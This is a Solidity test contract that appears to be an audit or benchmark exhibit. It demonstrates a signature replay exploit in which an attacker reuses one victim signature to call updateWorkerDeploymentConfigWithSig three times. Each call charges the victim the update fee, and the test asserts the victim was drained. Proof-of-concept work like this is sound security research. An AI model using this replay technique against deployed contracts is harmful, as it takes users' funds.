// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_268_L07_r1 is ExhibitHarness {
    uint256 private constant ALICE_PK = 0xA11CE;
    uint256 private constant FEE = 100e18;
    address private constant ATTACKER = address(0xBAD);
    address private constant FEE_WALLET = address(0xFEE);

    function exploit() internal override {
        address alice = vm.addr(ALICE_PK);

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        _configurePayments();

        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = bytes32("replay-project");
        bytes32 requestID = _createAndPickup(pid, alice);

        string memory cfg = "updated-config";
        bytes memory sig = _signUpdate(pid, cfg);

        _victim(alice);
        _attacker(FEE_WALLET);
        _protocol(address(blueprint));

        vm.startPrank(ATTACKER);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, cfg, sig
        );
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, cfg, sig
        );
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, cfg, sig
        );
        vm.stopPrank();

        assertEq(mockToken.balanceOf(FEE_WALLET), 3 * FEE, "fee wallet did not receive replayed fees");
        assertEq(mockToken.balanceOf(alice), 1000e18 - 3 * FEE, "victim was not drained by replay");
    }

    function _configurePayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), FEE);
        blueprint.setFeeCollectionWalletAddress(FEE_WALLET);
    }

    function _createAndPickup(bytes32 pid, address alice) private returns (bytes32 requestID) {
        vm.prank(alice);
        requestID = blueprint.createAgentWithToken(
            pid,
            "proposal",
            address(0),
            "server",
            address(mockToken)
        );

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, requestID);
    }

    function _signUpdate(bytes32 pid, string memory cfg) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ALICE_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
